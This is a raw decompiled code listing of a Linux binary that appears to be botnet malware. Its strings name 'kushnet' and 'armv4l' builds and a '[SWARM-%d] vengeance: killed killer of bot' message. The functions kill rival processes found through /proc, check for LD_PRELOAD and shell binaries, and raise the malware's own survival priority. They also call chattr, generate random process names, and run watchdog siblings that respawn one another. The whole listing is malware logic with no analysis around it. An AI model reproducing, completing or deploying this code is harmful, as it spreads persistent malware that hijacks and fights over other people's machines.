              if (((iVar3 == 0) || (iVar3 = thunk_FUN_0043eb60(pcVar9,"box64"), iVar3 == 0)) ||
                 (iVar3 = thunk_FUN_0043eb60(pcVar9,&DAT_005140fa), iVar3 == 0)) {
                if ((local_2040[0] != '\0') &&
                   (pcVar9 = (char *)thunk_FUN_0043ea70(local_2040,0x20), pcVar9 != (char *)0x0)) {
                  for (; (*pcVar9 == ' ' || (*pcVar9 == '\t')); pcVar9 = pcVar9 + 1) {
                  }
                  iVar3 = FUN_00410a91(pcVar9);
                  if ((iVar3 != 0) ||
                     (iVar3 = FUN_0041015d(pcVar9,&PTR_s_kushnet_0054f3e0), iVar3 != 0))
                  goto LAB_00413690;
                }
              }
              else {
                if (cVar1 != '\0') goto LAB_004134c8;
LAB_0041371e:
                lVar10 = thunk_FUN_0043f7e0(local_3040,"/bin/bash");
                if ((((lVar10 == 0) &&
                     (lVar10 = thunk_FUN_0043f7e0(local_3040,"/bin/sh"), lVar10 == 0)) &&
                    (((lVar10 = thunk_FUN_0043f7e0(local_3040,"/usr/bin/bash"), lVar10 == 0 &&
                      ((lVar10 = thunk_FUN_0043f7e0(local_3040,"/usr/bin/sh"), lVar10 == 0 &&
                       (lVar10 = thunk_FUN_0043f7e0(local_3040,"/bin/dash"), lVar10 == 0)))) &&
                     (lVar10 = thunk_FUN_0043f7e0(local_3040,"/usr/bin/dash"), lVar10 == 0)))) &&
                   ((lVar10 = thunk_FUN_0043f7e0(local_3040,"/bin/busybox"), lVar10 == 0 &&
                    (lVar10 = thunk_FUN_0043f7e0(local_3040,"/sbin/init"), lVar10 == 0))))
                goto LAB_00413582;
              }
            }
            goto LAB_004132e5;
          }
          if (local_3040[0] != '\0') goto LAB_004133fc;
LAB_00413582:
          uVar4 = FUN_0041015d(local_3100,&PTR_s_kushnet_0054f3e0);
          if (uVar4 == 0) {
            uVar4 = FUN_0041015d(local_3040,&PTR_s_kushnet_0054f3e0);
          }
          iVar3 = FUN_0041015d(local_3100,&PTR_s_kushnet_0054f3e0);
          if ((iVar3 == 0) && (iVar3 = FUN_0041015d(local_3040,&PTR_s_kushnet_0054f3e0), iVar3 == 0)
             ) {
            FUN_0041015d(local_2040,&PTR_s_kushnet_0054f3e0);
          }
          iVar3 = FUN_0041015d(local_3100,&PTR_s_armv4l_0054f380);
          if (iVar3 == 0) {
            FUN_0041015d(local_3040,&PTR_s_armv4l_0054f380);
          }
          iVar3 = FUN_00411419(param_1 & 0xffffffff);
          uVar7 = FUN_00412c32(local_3100);
          if (uVar7 != 0) {
            uVar7 = FUN_00412217(local_3100,local_3040);
          }
          uVar5 = 0;
          if (local_3040[0] != '\0') {
            uVar6 = thunk_FUN_0043ec50(local_3040);
            uVar5 = FUN_0040ff64(local_3040,uVar6);
          }
          if (((uVar4 & 1) == 0) && (iVar3 == 1 || (uVar7 & 1) != 0)) goto LAB_004132e5;
          if ((uVar4 & uVar5) == 0) {
            if (uVar5 != 0) {
LAB_0041382d:
              if ((local_3040[0] != '\0') &&
                 (uVar4 = FUN_00410a91(local_3040), ((uVar4 ^ 1) & uVar7) != 0)) goto LAB_004132e5;
            }
          }
          else if (local_3040[0] != '\0') {
            iVar3 = FUN_00410a91(local_3040);
            if (iVar3 != 0) goto LAB_0041382d;
            goto LAB_004132e5;
          }
          if ((local_3100[0] != '\0') &&
             ((iVar3 = FUN_00412869(local_3100), iVar3 != 0 &&
              (iVar3 = FUN_0041318c(param_1 & 0xffffffff,local_3100), iVar3 != 0))))
          goto LAB_0041339b;
          if (local_3040[0] == '\0') {
LAB_00413959:
            FUN_0045c180(local_30c0,0x40,2,0x40,"/proc/%d/environ",param_1 & 0xffffffff);
            iVar3 = FUN_004105d6(local_30c0,local_1040,0x1000);
            iVar8 = 0;
            while (iVar8 < iVar3) {
              for (lVar10 = (long)iVar8;
                  (iVar11 = (int)lVar10, iVar11 < iVar3 && (local_1040[lVar10] != '\0'));
                  lVar10 = lVar10 + 1) {
              }
              if ((0xb < iVar11 - iVar8) &&
                 (iVar8 = FUN_004043e7(local_1040 + iVar8,iVar11 - iVar8,"LD_PRELOAD="), iVar8 != -1
                 )) goto LAB_00413690;
              iVar8 = iVar11 + 1;
            }
            goto LAB_004132e5;
          }
          lVar10 = thunk_FUN_0043f7e0(local_3040,&DAT_00513c51);
          if (((lVar10 == 0) && (lVar10 = thunk_FUN_0043f7e0(local_3040," (deleted)"), lVar10 == 0))
             && (iVar3 = FUN_00410a91(local_3040), iVar3 == 0)) {
            if (local_3040[0] != '\0') {
              puVar12 = local_30c0;
              for (lVar10 = 0x20; lVar10 != 0; lVar10 = lVar10 + -1) {
                *puVar12 = 0;
                puVar12 = puVar12 + (ulong)bVar13 * -2 + 1;
              }
              pcVar9 = local_1040;
              for (lVar10 = 0x20; lVar10 != 0; lVar10 = lVar10 + -1) {
                pcVar9[0] = '\0';
                pcVar9[1] = '\0';
                pcVar9[2] = '\0';
                pcVar9[3] = '\0';
                pcVar9 = pcVar9 + ((ulong)bVar13 * -2 + 1) * 4;
              }
              uVar6 = FUN_00457fa0();
              lVar10 = FUN_00412e5c(uVar6,local_30c0);
              if ((((0 < lVar10) &&
                   (lVar10 = FUN_00412e5c(param_1 & 0xffffffff,local_1040), 0 < lVar10)) &&
                  (iVar3 = thunk_FUN_0043eb60(local_30c0,local_1040), iVar3 != 0)) &&
                 (((lVar10 = thunk_FUN_0043f7e0(local_3040,&DAT_00513c51), lVar10 != 0 ||
                   (lVar10 = thunk_FUN_0043f7e0(local_3040," (deleted)"), lVar10 != 0)) ||
                  (iVar3 = FUN_00410a91(local_3040), iVar3 != 0)))) goto LAB_00413690;
            }
            goto LAB_00413959;
          }
LAB_00413690:
          uVar4 = 0;
        }
        else {
          FUN_00412900(param_1 & 0xffffffff);
LAB_0041339b:
          uVar4 = 1;
        }
        if (local_3040[0] == '\0') {
          uVar7 = 0;
          if ((local_3100[0] != '\0') &&
             (iVar3 = FUN_0041015d(local_3100,&PTR_s_kushnet_0054f3e0), iVar3 != 0)) {
            uVar7 = FUN_00412c32(local_3100);
            uVar7 = uVar7 ^ 1;
          }
        }
        else {
          uVar7 = FUN_00410a91(local_3040);
        }
        iVar3 = FUN_00412c32(local_3100);
        if (((iVar3 == 0) || (iVar3 = FUN_00412217(local_3100,local_3040), iVar3 == 0)) ||
           (iVar3 = FUN_00410a91(local_3040), iVar3 != 0)) {
          uVar7 = uVar7 | uVar4;
          goto LAB_00413a06;
        }
      }
    }
  }
LAB_004132e5:
  uVar7 = 0;
LAB_00413a06:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar7;
  }
  FUN_0045c240();
}

// ---- FUN_00413c8e @ 00413c8e ----

void FUN_00413c8e(void)

{
  char *pcVar1;
  int iVar2;
  long lVar3;
  long lVar4;
  ulong uVar5;
  undefined **ppuVar6;
  long in_FS_OFFSET;
  char *local_278;
  undefined1 local_270 [64];
  char local_230 [512];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  lVar3 = FUN_0042bf70("/proc/sched_debug","r");
  if (lVar3 != 0) {
LAB_00413cd2:
    lVar4 = FUN_0042bc30(local_230,0x200,lVar3);
    if (lVar4 != 0) {
      ppuVar6 = &PTR_s_kworker_0054a0e0;
      do {
        if (*ppuVar6 == (undefined *)0x0) goto LAB_00413cd2;
        ppuVar6 = ppuVar6 + 1;
        lVar4 = thunk_FUN_0043f7e0(local_230);
        pcVar1 = local_230;
      } while (lVar4 == 0);
      do {
        while( true ) {
          local_278 = pcVar1;
          if (*local_278 == '\0') goto LAB_00413cd2;
          if ((byte)(*local_278 - 0x30U) < 10) break;
          pcVar1 = local_278 + 1;
        }
        uVar5 = FUN_00420da0(local_278,&local_278,10);
        pcVar1 = local_278;
      } while ((((0xfffd < uVar5 - 2) ||
                (iVar2 = FUN_0040fcb0(uVar5 & 0xffffffff), pcVar1 = local_278, iVar2 != 0)) ||
               (iVar2 = FUN_00410cfe(), pcVar1 = local_278, iVar2 == 0)) ||
              ((iVar2 = FUN_00412869(local_270), pcVar1 = local_278, iVar2 == 0 ||
               (iVar2 = FUN_0041318c(uVar5 & 0xffffffff,local_270), pcVar1 = local_278, iVar2 == 0))
              ));
      FUN_00413a30(uVar5 & 0xffffffff);
      FUN_00413040(uVar5 & 0xffffffff);
      FUN_004128b4(uVar5 & 0xffffffff);
      goto LAB_00413cd2;
    }
    FUN_0042b970(lVar3);
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_0045c240();
}

// ---- FUN_00413dcb @ 00413dcb ----

void FUN_00413dcb(long param_1)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  long lVar4;
  long in_FS_OFFSET;
  uint local_28;
  uint local_24;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  uVar1 = FUN_00456800(0);
  iVar2 = FUN_00457fa0();
  uVar3 = FUN_004059c5();
  local_28 = iVar2 << 0x10 ^ uVar3 ^ uVar1;
  iVar2 = FUN_00459f30("/dev/urandom",0);
  if (-1 < iVar2) {
    lVar4 = FUN_00459ff0(iVar2,&local_24,4);
    if (lVar4 == 4) {
      local_28 = local_28 ^
                 (local_24 >> 0x18 | (local_24 & 0xff0000) >> 8 | (local_24 & 0xff00) << 8 |
                 local_24 << 0x18);
    }
    FUN_00459d80(iVar2);
  }
  lVar4 = 0;
  do {
    iVar2 = FUN_00420d10(&local_28);
    *(char *)(param_1 + lVar4) = "abcdefghijklmnopqrstuvwxyz0123456789"[(ulong)(long)iVar2 % 0x24];
    lVar4 = lVar4 + 1;
  } while (lVar4 != 0x17);
  *(undefined1 *)(param_1 + 0x17) = 0;
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return;
}

// ---- FUN_00413e92 @ 00413e92 ----

undefined8 FUN_00413e92(undefined8 param_1,undefined8 param_2)

{
  int iVar1;
  undefined8 uVar2;
  undefined1 uVar3;
  char cVar4;
  char cVar5;
  
  iVar1 = FUN_00457970();
  cVar5 = '\0';
  cVar4 = iVar1 < 0;
  uVar3 = iVar1 == 0;
  if ((bool)uVar3) {
    iVar1 = FUN_00459f30("/dev/null",2);
    if (iVar1 != -1) {
      FUN_00459db0(iVar1,0);
      FUN_00459db0(iVar1,1);
      FUN_00459db0(iVar1,2);
      if (2 < iVar1) {
        FUN_00459d80(iVar1);
      }
    }
    FUN_00456d80(param_1,"chattr",&DAT_00514184,&DAT_00557600,0);
    cVar5 = '\0';
    cVar4 = '\0';
    uVar3 = 1;
    iVar1 = FUN_00456d50();
  }
  if (!(bool)uVar3 && cVar5 == cVar4) {
    uVar2 = FUN_00459ce0(iVar1,0,1,param_2);
    return uVar2;
  }
  return param_2;
}

// ---- FUN_00413f6b @ 00413f6b ----

void FUN_00413f6b(undefined4 param_1,undefined8 param_2,undefined8 param_3,int param_4)

{
  bool bVar1;
  int *piVar2;
  undefined4 uVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  long lVar8;
  long lVar9;
  long lVar10;
  char *pcVar11;
  int extraout_EDX;
  int iVar12;
  uint uVar13;
  undefined1 *puVar14;
  ulong uVar15;
  undefined1 *puVar16;
  undefined8 uVar17;
  undefined4 *puVar18;
  ulong unaff_R14;
  long in_FS_OFFSET;
  undefined1 uVar19;
  bool bVar20;
  char cVar21;
  byte bVar22;
  char cVar23;
  undefined1 local_4030 [16384];
  
  bVar22 = 0;
  puVar16 = &stack0xffffffffffffffd0;
  do {
    puVar14 = puVar16;
    *(undefined8 *)(puVar14 + -0x1000) = *(undefined8 *)(puVar14 + -0x1000);
    puVar16 = puVar14 + -0x1000;
  } while (puVar14 + -0x1000 != local_4030);
  *(undefined4 *)(puVar14 + -0x1194) = param_1;
  *(undefined8 *)(puVar14 + -0x1170) = param_2;
  *(undefined8 *)(puVar14 + -0x1188) = param_3;
  *(undefined8 *)(puVar14 + 0x2ff0) = *(undefined8 *)(in_FS_OFFSET + 0x28);
  *(undefined8 *)(puVar14 + -0x11a0) = 0x413fc0;
  FUN_00458840(0,0);
  *(undefined8 *)(puVar14 + -0x11a0) = 0x413fd3;
  lVar8 = FUN_0042bf70("/proc/self/oom_score_adj","w");
  if (lVar8 != 0) {
    *(undefined8 *)(puVar14 + -0x11a0) = 0x413fe8;
    FUN_0042c590(0x30,lVar8);
    *(undefined8 *)(puVar14 + -0x11a0) = 0x413ff0;
    FUN_0042b970(lVar8);
  }
  *(undefined8 *)(puVar14 + -0x11a0) = 0x413ff5;
  uVar3 = FUN_00457fa0();
  uVar15 = 0;
  *(undefined8 *)(puVar14 + -0x11a0) = 0x414009;
  FUN_0045a620(0,uVar3,0);
  *(undefined8 *)(puVar14 + -0x11a0) = 0x414015;
  lVar8 = FUN_00456a30("/proc");
  if (lVar8 != 0) {
    while( true ) {
      *(undefined8 *)(puVar14 + -0x11a0) = 0x414025;
      lVar9 = FUN_00456c30(lVar8);
      if ((lVar9 == 0) || (uVar15 == 0x800)) break;
      if ((byte)(*(char *)(lVar9 + 0x13) - 0x30U) < 10) {
        *(undefined8 *)(puVar14 + -0x11a0) = 0x414047;
        uVar3 = FUN_004205e0(lVar9 + 0x13);
        (&DAT_005550c0)[uVar15] = uVar3;
        uVar15 = uVar15 + 1;
      }
    }
    *(undefined8 *)(puVar14 + -0x11a0) = 0x414059;
    FUN_004568d0(lVar8);
  }
  *(undefined4 *)(puVar14 + -0x1180) = 1;
  puVar14[-0x1161] = param_4 != 0;
  *(undefined4 *)(puVar14 + -0x118c) = 0;
  do {
    *(undefined8 *)(puVar14 + -0x11a0) = 0x414079;
    FUN_0045b1c0();
    piVar2 = DAT_00558720;
    if (DAT_00558720 != (int *)0x0) {
      if (DAT_00558720[9] != 0) {
        cVar23 = '\0';
        uVar17 = 0;
        cVar21 = '\0';
        uVar19 = 1;
        goto LAB_004142d2;
      }
      *(undefined8 *)(puVar14 + -0x11a0) = 0x41409c;
      iVar12 = FUN_00457fa0();
      unaff_R14 = 0;
      piVar2[(long)*(int *)(puVar14 + -0x1194) + 1] = iVar12;
      *(undefined8 *)(puVar14 + -0x11a0) = 0x4140b6;
      lVar8 = FUN_00456a30("/proc");
      if (lVar8 != 0) {
        while( true ) {
          *(undefined8 *)(puVar14 + -0x11a0) = 0x4140ca;
          lVar9 = FUN_00456c30(lVar8);
          if ((lVar9 == 0) || (unaff_R14 == 0x800)) break;
          if ((byte)(*(char *)(lVar9 + 0x13) - 0x30U) < 10) {
            *(undefined8 *)(puVar14 + -0x11a0) = 0x4140ec;
            uVar3 = FUN_004205e0(lVar9 + 0x13);
            *(undefined4 *)(puVar14 + unaff_R14 * 4 + -0x1150) = uVar3;
            unaff_R14 = unaff_R14 + 1;
          }
        }
        *(undefined8 *)(puVar14 + -0x11a0) = 0x4140fe;
        FUN_004568d0(lVar8);
        piVar2 = DAT_00558720;
        iVar12 = *DAT_00558720;
        *(int *)(puVar14 + -0x1190) = iVar12;
        if (iVar12 < 2) {
          bVar20 = false;
        }
        else {
          *(undefined8 *)(puVar14 + -0x11a0) = 0x414119;
          iVar12 = FUN_004204e0(iVar12,0);
          bVar20 = iVar12 != 0;
        }
        lVar8 = 0;
        do {
          if ((*(int *)(puVar14 + -0x1194) != (int)lVar8) &&
             (iVar12 = piVar2[lVar8 + 1], 1 < iVar12)) {
            *(undefined8 *)(puVar14 + -0x11a0) = 0x414155;
            iVar12 = FUN_004204e0(iVar12,0);
            if (iVar12 != 0) goto LAB_00414164;
          }
          lVar8 = lVar8 + 1;
        } while (lVar8 != 6);
        if (!bVar20) goto LAB_004142e7;
LAB_00414164:
        bVar1 = false;
        lVar8 = 0;
LAB_0041416a:
        if ((int)lVar8 < (int)unaff_R14) {
          iVar12 = *(int *)(puVar14 + lVar8 * 4 + -0x1150);
          if (1 < iVar12) {
            *(undefined8 *)(puVar14 + -0x11a0) = 0x414186;
            iVar5 = FUN_00457fa0();
            if (iVar5 != iVar12) {
              lVar9 = 0;
              do {
                if ((int)uVar15 <= (int)lVar9) {
                  lVar9 = 1;
                  goto LAB_004141b4;
                }
                lVar9 = lVar9 + 1;
              } while (*(int *)(&DAT_005550bc + lVar9 * 4) != iVar12);
            }
          }
          goto LAB_00414236;
        }
        if ((bVar1) && (puVar14[-0x1161] != '\0')) {
          pcVar11 = "sibling";
          if (bVar20) {
            pcVar11 = "bot";
          }
          *(undefined8 *)(puVar14 + -0x11a0) = 0x41427b;
          FUN_0045c080(PTR_DAT_0054faa8,2,"[SWARM-%d] vengeance: killed killer of %s\n",
                       *(undefined4 *)(puVar14 + -0x1194),pcVar11);
        }
        if (!bVar20) goto LAB_004142e7;
        *(undefined8 *)(puVar14 + -0x11a0) = 0x41428a;
        FUN_0045b1c0(100000);
        *(undefined8 *)(puVar14 + -0x11a0) = 0x414295;
        iVar12 = FUN_004204e0(*(undefined4 *)(puVar14 + -0x1190),0);
        if (iVar12 == 0) goto LAB_004142e7;
        *(undefined8 *)(puVar14 + -0x11a0) = 0x4142a8;
        iVar12 = FUN_00459cf0(*(undefined8 *)(puVar14 + -0x1188),1);
        if (iVar12 != 0) goto LAB_004142e7;
        *(undefined8 *)(puVar14 + -0x11a0) = 0x4142b1;
        iVar12 = FUN_00457970();
        cVar23 = '\0';
        cVar21 = iVar12 < 0;
        uVar19 = iVar12 == 0;
        if (!(bool)uVar19) goto LAB_004142d7;
        *(undefined8 *)(puVar14 + -0x11a0) = 0x4142bc;
        FUN_00458870();
        cVar23 = '\0';
        cVar21 = '\0';
        uVar19 = 1;
        *(undefined8 *)(puVar14 + -0x11a0) = 0x4142cd;
        FUN_00456d80(*(undefined8 *)(puVar14 + -0x1188),*(undefined8 *)(puVar14 + -0x1188),0);
LAB_004142cd:
        uVar17 = 1;
LAB_004142d2:
        *(undefined8 *)(puVar14 + -0x11a0) = 0x4142d7;
        FUN_00456d50(uVar17);
        iVar12 = extraout_EDX;
LAB_004142d7:
        if ((!(bool)uVar19 && cVar23 == cVar21) && (DAT_00558720 != (int *)0x0)) {
          *DAT_00558720 = iVar12;
        }
LAB_004142e7:
        iVar12 = 0;
        do {
          if (*(int *)(puVar14 + -0x1194) != iVar12) {
            iVar5 = DAT_00558720[(long)iVar12 + 1];
            if (1 < iVar5) {
              *(undefined8 *)(puVar14 + -0x11a0) = 0x414314;
              iVar4 = FUN_004204e0(iVar5,0);
              if ((iVar4 != 0) && (*(int *)(puVar14 + -0x1194) < iVar12)) {
                *(undefined8 *)(puVar14 + -0x11a0) = 0x41432c;
                FUN_0045b1c0(150000);
                *(undefined8 *)(puVar14 + -0x11a0) = 0x414335;
                iVar5 = FUN_004204e0(iVar5,0);
                if (iVar5 != 0) {
                  *(undefined8 *)(puVar14 + -0x11a0) = 0x41433e;
                  iVar5 = FUN_00457970();
                  if (iVar5 == 0) goto code_r0x00414344;
                  if ((0 < iVar5) && (DAT_00558720 != (int *)0x0)) {
                    DAT_00558720[(long)iVar12 + 1] = iVar5;
                  }
                }
              }
            }
          }
          iVar12 = iVar12 + 1;
        } while (iVar12 != 6);
        uVar13 = 0;
        *(undefined8 *)(puVar14 + -0x11a0) = 0x4143c0;
        lVar8 = FUN_0042bf70("/proc/self/mountinfo","r");
        if (lVar8 != 0) {
          uVar13 = 0x811c9dc5;
          while( true ) {
            *(undefined8 *)(puVar14 + -0x11a0) = 0x4143ea;
            lVar9 = FUN_0042c250(puVar14 + 0x1ff0,1,0x1000,lVar8);
            if (lVar9 == 0) break;
            lVar10 = 0;
            do {
              pcVar11 = puVar14 + 0x1ff0 + lVar10;
              lVar10 = lVar10 + 1;
              uVar13 = ((int)*pcVar11 ^ uVar13) * 0x1000193;
            } while (lVar10 != lVar9);
          }
          *(undefined8 *)(puVar14 + -0x11a0) = 0x414413;
          FUN_0042b970(lVar8);
        }
        if (*(int *)(puVar14 + -0x1180) != 0) goto LAB_004144d0;
        if (((*(uint *)(puVar14 + -0x118c) != uVar13) && (DAT_00558720 != (int *)0x0)) &&
           (DAT_00558720[8] != uVar13)) {
          *(undefined8 *)(puVar14 + -0x11a0) = 0x41444d;
          lVar8 = FUN_00456a30("/proc");
          if (lVar8 != 0) {
            *(undefined8 *)(puVar14 + -0x11a0) = 0x41445a;
            uVar3 = FUN_00457fa0();
            *(undefined4 *)(puVar14 + -0x1190) = uVar3;
            *(undefined8 *)(puVar14 + -0x11a0) = 0x414463;
            uVar3 = FUN_00457fb0();
            *(undefined4 *)(puVar14 + -0x118c) = uVar3;
LAB_00414467:
            *(undefined8 *)(puVar14 + -0x11a0) = 0x41446f;
            lVar9 = FUN_00456c30(lVar8);
            if (lVar9 != 0) {
              if ((byte)(*(char *)(lVar9 + 0x13) - 0x30U) < 10) {
                *(undefined8 *)(puVar14 + -0x11a0) = 0x41448b;
                iVar12 = FUN_004205e0(lVar9 + 0x13);
                if ((1 < iVar12 && *(int *)(puVar14 + -0x1190) != iVar12) &&
                   (*(int *)(puVar14 + -0x118c) != iVar12)) {
                  lVar10 = 1;
                  do {
                    if ((DAT_00558720 != (int *)0x0) && (iVar12 == DAT_00558720[lVar10]))
                    goto LAB_00414467;
                    lVar10 = lVar10 + 1;
                  } while (lVar10 != 7);
                  *(undefined8 *)(puVar14 + -0x11a0) = 0x4145bb;
                  FUN_0045c180(puVar14 + 0xff0,0x1000,2,0x1000,"/proc/%s/exe",lVar9 + 0x13);
                  *(undefined8 *)(puVar14 + -0x11a0) = 0x4145d5;
                  lVar9 = FUN_0045a010(puVar14 + 0xff0,puVar14 + 0x1ff0,0xfff);
                  if (0 < lVar9) {
                    puVar14[lVar9 + 0x1ff0] = 0;
                    *(undefined8 *)(puVar14 + -0x11a0) = 0x41460e;
                    FUN_0045c180(puVar14 + 0xeb0,0x40,2,0x40,"/proc/%d/comm",iVar12);
                    *(undefined8 *)(puVar14 + -0x11a0) = 0x414622;
                    lVar9 = FUN_0042bf70(puVar14 + 0xeb0,"r");
                    if (lVar9 == 0) {
LAB_0041468e:
                      uVar6 = 0;
                    }
                    else {
                      puVar18 = (undefined4 *)(puVar14 + 0xef0);
                      for (lVar10 = 0x40; lVar10 != 0; lVar10 = lVar10 + -1) {
                        *puVar18 = 0;
                        puVar18 = puVar18 + (ulong)bVar22 * -2 + 1;
                      }
                      *(undefined8 *)(puVar14 + -0x11a0) = 0x414650;
                      lVar10 = FUN_0042bc30(puVar14 + 0xef0,0x100,lVar9);
                      if (lVar10 != 0) {
                        *(undefined8 *)(puVar14 + -0x11a0) = 0x414669;
                        lVar10 = thunk_FUN_0043ebf0(puVar14 + 0xef0,&DAT_00517bfc);
                        puVar14[lVar10 + 0xef0] = 0;
                      }
                      *(undefined8 *)(puVar14 + -0x11a0) = 0x414679;
                      FUN_0042b970(lVar9);
                      *(undefined8 *)(puVar14 + -0x11a0) = 0x414686;
                      pcVar11 = (char *)FUN_0043ec10(puVar14 + 0xef0);
                      if (pcVar11 == (char *)0x0) goto LAB_0041468e;
                      *(undefined8 *)(puVar14 + -0x11a0) = 0x41469b;
                      uVar6 = FUN_00412760(pcVar11);
                      if (*pcVar11 == '[') {
                        *(undefined8 *)(puVar14 + -0x11a0) = 0x4146ad;
                        lVar9 = thunk_FUN_0043ec50(pcVar11);
                        if (pcVar11[lVar9 + -1] == ']') {
                          *(undefined8 *)(puVar14 + -0x11a0) = 0x4146c2;
                          uVar7 = FUN_00412760(puVar14 + 0x1ff0);
                          uVar6 = uVar6 | uVar7;
                        }
                      }
                      *(undefined8 *)(puVar14 + -0x11a0) = 0x4146cd;
                      FUN_0043c9f0(pcVar11);
                    }
                    *(undefined8 *)(puVar14 + -0x11a0) = 0x4146da;
                    iVar5 = FUN_00412760(puVar14 + 0x1ff0);
                    if (iVar5 != 0 || uVar6 != 0) {
                      *(undefined8 *)(puVar14 + -0x11a0) = 0x4146ef;
                      FUN_004204e0(iVar12,9);
                    }
                  }
                }
              }
              goto LAB_00414467;
            }
            *(undefined8 *)(puVar14 + -0x11a0) = 0x4144d0;
            FUN_004568d0(lVar8);
          }
LAB_004144d0:
          if (DAT_00558720 != (int *)0x0) {
            DAT_00558720[8] = uVar13;
          }
        }
        *(undefined4 *)(puVar14 + -0x1180) = 0;
        puVar16 = puVar14 + -0x1150;
        puVar18 = &DAT_005550c0;
        for (uVar15 = (ulong)(uint)((int)unaff_R14 * 4); uVar15 != 0; uVar15 = uVar15 - 1) {
          *(undefined1 *)puVar18 = *puVar16;
          puVar16 = puVar16 + (ulong)bVar22 * -2 + 1;
          puVar18 = (undefined4 *)((long)puVar18 + (ulong)bVar22 * -2 + 1);
        }
        goto LAB_004144fb;
      }
    }
    uVar13 = *(uint *)(puVar14 + -0x118c);
    unaff_R14 = uVar15 & 0xffffffff;
LAB_004144fb:
    *(uint *)(puVar14 + -0x118c) = uVar13;
    uVar15 = unaff_R14 & 0xffffffff;
  } while( true );
code_r0x00414344:
  *(undefined8 *)(puVar14 + -0x11a0) = 0x414349;
  FUN_00458870();
  *(undefined8 *)(puVar14 + -0x11a0) = 0x414374;
  FUN_0045c180(puVar14 + 0x1ff0,0x10,2,0x10,"--swarm=%d",iVar12);
  cVar23 = '\0';
  cVar21 = '\0';
  uVar19 = 1;
  *(undefined8 *)(puVar14 + -0x11a0) = 0x414388;
  FUN_00456d80(*(undefined8 *)(puVar14 + -0x1170),*(undefined8 *)(puVar14 + -0x1170),
               puVar14 + 0x1ff0,0);
  goto LAB_004142cd;
  while (lVar9 = lVar9 + 1, lVar9 != 7) {
LAB_004141b4:
    if (DAT_00558720[lVar9] == iVar12) {
      *(undefined4 *)(puVar14 + -0x117c) = 1;
      goto LAB_004141cc;
    }
  }
  *(undefined4 *)(puVar14 + -0x117c) = 0;
LAB_004141cc:
  *(int *)(puVar14 + -0x1168) = *DAT_00558720;
  *(undefined8 *)(puVar14 + -0x11a0) = 0x4141db;
  iVar5 = FUN_004204e0(iVar12,0);
  if (iVar5 == 0) {
    *(undefined1 **)(puVar14 + -0x1160) = puVar14 + 0xef0;
    *(undefined8 *)(puVar14 + -0x11a0) = 0x41420e;
    FUN_0045c180(puVar14 + 0xef0,0x40,2,0x40,"/proc/%d/exe",iVar12);
    *(undefined1 **)(puVar14 + -0x1178) = puVar14 + 0xff0;
    *(undefined8 *)(puVar14 + -0x11a0) = 0x41422d;
    lVar9 = FUN_0045a010(*(undefined8 *)(puVar14 + -0x1160),puVar14 + 0xff0,0xfff);
    if (lVar9 < 1) goto LAB_00414236;
    *(undefined1 **)(puVar14 + -0x1160) = puVar14 + 0x1ff0;
    *(undefined8 *)(puVar14 + -0x11a0) = 0x41453b;
    lVar9 = FUN_0045a010("/proc/self/exe",puVar14 + 0x1ff0,0xfff);
    if (0 < lVar9) {
      puVar14[lVar9 + 0x1ff0] = 0;
      *(undefined8 *)(puVar14 + -0x11a0) = 0x414557;
      iVar5 = thunk_FUN_0043eb60(*(undefined8 *)(puVar14 + -0x1178));
      if (iVar5 == 0) goto LAB_00414236;
    }
  }
  if ((*(int *)(puVar14 + -0x1190) != iVar12 && *(int *)(puVar14 + -0x1168) != iVar12) &&
      *(int *)(puVar14 + -0x117c) == 0) {
    bVar1 = true;
    *(undefined8 *)(puVar14 + -0x11a0) = 0x41458e;
    FUN_004204e0(iVar12,9);
  }
LAB_00414236:
  lVar8 = lVar8 + 1;
  goto LAB_0041416a;
}

// ---- FUN_0041492d @ 0041492d ----

undefined8 FUN_0041492d(undefined4 param_1)

{
  int iVar1;
  undefined4 uVar2;
  undefined8 uVar3;
  undefined2 uVar4;
  long in_FS_OFFSET;
  undefined8 local_40;
  undefined8 uStack_38;
  undefined8 local_30;
  undefined8 uStack_28;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  local_40 = 0;
  uStack_38 = 0;
  local_30 = 0;
  uStack_28 = 0;
  uVar4 = CONCAT11((char)param_1,(char)((uint)param_1 >> 8));
  iVar1 = FUN_0040fd35("/proc/net/tcp",uVar4,&local_40);
  if (iVar1 != 0) {
    iVar1 = FUN_0040fd35("/proc/net/tcp6",uVar4,&local_40);
    if (iVar1 != 0) {
      iVar1 = FUN_0040fd35("/proc/net/udp",uVar4,&local_40);
      if (iVar1 != 0) {
        iVar1 = FUN_0040fd35("/proc/net/udp6",uVar4,&local_40);
        if (iVar1 != 0) {
          uVar3 = 0;
          goto LAB_004149ca;
        }
      }
    }
  }
  uVar2 = FUN_00457fa0();
  FUN_004106b0(&local_40,uVar2);
  uVar3 = 1;
LAB_004149ca:
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return uVar3;
}

// ---- FUN_00414b9a @ 00414b9a ----

void FUN_00414b9a(void)

{
  if (DAT_0055b880 == 0) {
    DAT_0055b880 = 1;
    DAT_0055b884 = FUN_0045a010("/proc/self/exe",&DAT_0055b8a0,0xfff);
    if (DAT_0055b884 < 1) {
      DAT_0055b8a0 = 0;
      DAT_0055b884 = 0;
    }
    else {
      (&DAT_0055b8a0)[DAT_0055b884] = 0;
    }
    return;
  }
  return;
}

// ---- FUN_00414bf1 @ 00414bf1 ----

void FUN_00414bf1(void)

{
  char *pcVar1;
  undefined1 *puVar2;
  undefined1 *puVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  long lVar8;
  char *pcVar9;
  long *plVar10;
  undefined1 *puVar11;
  int iVar12;
  long in_FS_OFFSET;
  undefined1 local_5030 [20480];
  
  puVar2 = &stack0xffffffffffffffd0;
  do {
    puVar11 = puVar2;
    *(undefined8 *)(puVar11 + -0x1000) = *(undefined8 *)(puVar11 + -0x1000);
    puVar2 = puVar11 + -0x1000;
  } while (puVar11 + -0x1000 != local_5030);
